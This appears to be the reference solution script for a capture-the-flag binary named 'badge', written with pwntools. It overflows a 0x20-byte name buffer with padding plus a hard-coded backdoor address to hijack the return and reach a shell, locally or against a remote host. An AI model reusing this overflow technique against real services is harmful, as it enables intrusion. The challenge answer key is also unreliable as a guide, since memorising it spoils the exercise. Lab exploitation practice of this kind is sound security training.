#!/usr/bin/env python3
"""badge 参考解

本地:  python3 solve.py
远程:  python3 solve.py REMOTE 127.0.0.1 10001
交互:  在命令后面加 INTERACTIVE
"""
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './badge'
BACKDOOR = 0x401176            # nm badge | grep backdoor
OFFSET = 0x20 + 8              # char buf[0x20] + saved rbp


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil("请输入访客姓名：".encode())
io.sendline(b'A' * OFFSET + p64(BACKDOOR))

if args.INTERACTIVE:
    io.interactive()
else:
    print(io.recvall(timeout=3).decode(errors='replace'), end='')
